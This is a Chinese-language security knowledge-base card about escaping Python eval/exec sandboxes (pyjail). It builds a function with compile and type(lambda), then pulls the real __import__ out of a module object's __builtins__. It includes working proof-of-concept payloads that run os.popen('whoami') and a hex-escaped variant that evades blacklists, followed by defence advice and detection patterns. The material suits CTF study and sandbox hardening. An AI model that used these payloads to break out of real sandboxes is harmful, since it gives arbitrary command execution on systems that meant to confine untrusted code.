---
id: binary-pwn-sandbox-escape-python-compile-functiontype-module-builtins
title: pyjail 用 compile + FunctionType 构造函数，经模块对象 __builtins__ 取回真实内建
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: pyjail-compile-functiontype-module-builtins
tags:
- python
- pyjail
- sandbox-escape
- functiontype
- compile
- code-object
- builtins
- rce
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V944
  verified_at: '2026-11-18T02:50:38+08:00'
  notes: 已对照原文核对：原文'利用complie构建'段 payload type(lambda*a:1)(compile('a.__builtins__["__import__"]("os").popen("whoami").read()','','eval'),dict(a=base64))() 与卡一致，__import__ 被 Markdown 吞掉的还原正确。本机 Python 3.12 复现同类 payload 成功返回命令输出，FunctionType=type(lambda) 与模块 __builtins__ 为 dict 均成立。dedup_review 理由成立：deleted-builtins-module-recovery 依赖 importlib.reload/del sys.modules 或命名空间内可用 __import__，set-builtin-fake-import-globals 依赖伪造 __import__+from-import __globals__，本卡以 compile+FunctionType 自选 globals，不需要命名空间内 __import__，触发条件不同；pickle-marshal-functiontype 属反序列化域。未在目标 jail 复跑；原文无版本区间，未设 versions。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-python-compile-functiontype-module-builtins/
draft: false
kb_aliases:
- type(lambda) 构造函数
- FunctionType(compile(...))
- 模块 __builtins__ 取回内建
- dict(a=base64) 逃逸
- compile 构造 code object 执行
---

## 一句话结论

在只对源码做黑名单的 eval/exec 沙箱里，`type(lambda*a:1)(compile(src, '', 'eval'), dict(a=<任意已加载模块>))()` 会以攻击者自选的 globals 创建并调用一个函数；模块对象的 `__builtins__` 仍指向解释器真实内建，因此即使当前命名空间的 `__builtins__` 被清空、`__import__` 不可用，也能取回真实的 `__import__` 执行任意命令。

## 原理

- `compile(src, filename, mode)` 把源码字符串编译成 code object；`type(lambda*a:1)` 就是 `types.FunctionType`；`FunctionType(code, globals)` 用指定的 globals 字典创建函数对象，调用时以该字典作为全局命名空间执行 code。攻击者因此可以把执行上下文换成一个自己构造的字典，而不是 jail 提供的受限命名空间。
- 每个 Python 模块执行时，其 globals 字典里都会写入 `__builtins__`（模块属性即其 `__dict__` 条目），指向解释器真实的 builtins 模块/字典。把任意模块（如 `base64`、`json`）作为全局变量 `a` 传入后，`a.__builtins__['__import__']` 就是未被 jail 删减的原始 `__import__`。
- 与 `__import__('types').__builtins__` 路线不同：本条不需要 jail 命名空间里存在 `__import__`，只需要能引用任意一个真实模块对象；与手工 `types.CodeType` 构造不同：`compile` 直接产出当前解释器版本的合法 code object，无需逐个填写 16 个 `co_*` 字段。
- 为什么成立：函数对象的 globals 是显式参数，`exec`/`eval` 的命名空间隔离只隔离了当前帧，模块对象作为受信任的“内建桥梁”仍然可达。

## 触发条件

- 目标只允许执行表达式，并用源码黑名单过滤 `eval`、`exec`、`import`、`os` 等危险词；`compile`、`type` 仍可调用（或可经对象图取到）。
- 攻击者能在表达式中引用至少一个真实模块对象（如命名空间残留的 `base64`/`json`，或经子类遍历取得的模块）；没有任何模块引用时本条不成立。
- 无进程级隔离，取回 `__import__` 后可直接执行命令。

## 利用步骤

1. 取得模块引用 `a`，需要时用字符串拼接/转义绕过黑名单。
2. 构造 payload 字符串，经 `a.__builtins__['__import__']('os')` 调用命令。
3. `compile(payload, '', 'eval')` 得到 code object；`type(lambda*a:1)(code, dict(a=a))()` 以自选 globals 执行。
4. 若 payload 是多条语句，把 mode 改为 `'exec'`。

## PoC

```python
# 原文 payload（已把原文被 Markdown 吃掉的 __import__ 还原）
type(lambda*a:1)(
    compile('a.__builtins__["__import__"]("os").popen("whoami").read()', '', 'eval'),
    dict(a=base64),
)()
```

变体：属性名/函数名用转义或 getattr 拼出，绕过 `__builtins__`/`eval` 字符串黑名单：

```python
getattr(base64, '\x5f\x5fb\x75iltins\x5f\x5f').get('ev\x61l')(
    '\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f(\x27os\x27).popen(\x27whoami\x27).read()'
)
```

## 变体与关联

- 手工 CodeType 变体：`a = lambda*a: 1; a.__code__ = type(target.__code__)(co_argcount, ...)`，按目标 Python 版本复制 16 个字段并改写 `co_code`/`co_consts`，见 `web-python-codetype-function-code-hijack`。
- `compile` 突破单表达式限制（`exec(compile(...,'','exec'))`）见 `binary-pwn-sandbox-escape-python-eval-filter-bypass`。
- 取不到模块引用时，先沿 `().__class__.__bases__[0].__subclasses__()` 找 `catch_warnings`/`BuiltinImporter` 等类的 `__globals__` 拿模块或 builtins，见 `binary-pwn-sandbox-escape-python-jail-subclass-traversal`。
- 若 jail 连 `type`/`compile` 都删了，可用子类遍历找回 builtins 后重新取回它们。

## 检测与防御

- 不要用源码黑名单：改用 AST 白名单，拒绝 `Call`/`Attribute`/`Subscript` 的危险组合，并对 `compile`/`type`/`getattr` 做显式禁用或包装。
- 审计 `code.__new__`、`function.__new__` 事件，检测运行期异常构造的 code/function 对象。
- 即使删减 `__builtins__`，也要假设模块对象带有真实内建：从根本上把不可信代码放进独立进程/容器，限制文件、网络与 exec。
- 检测信号：输入中出现 `compile(`、`type(lambda`、`FunctionType`、`dict(a=`、`__builtins__` 与模块名组合等 pattern。
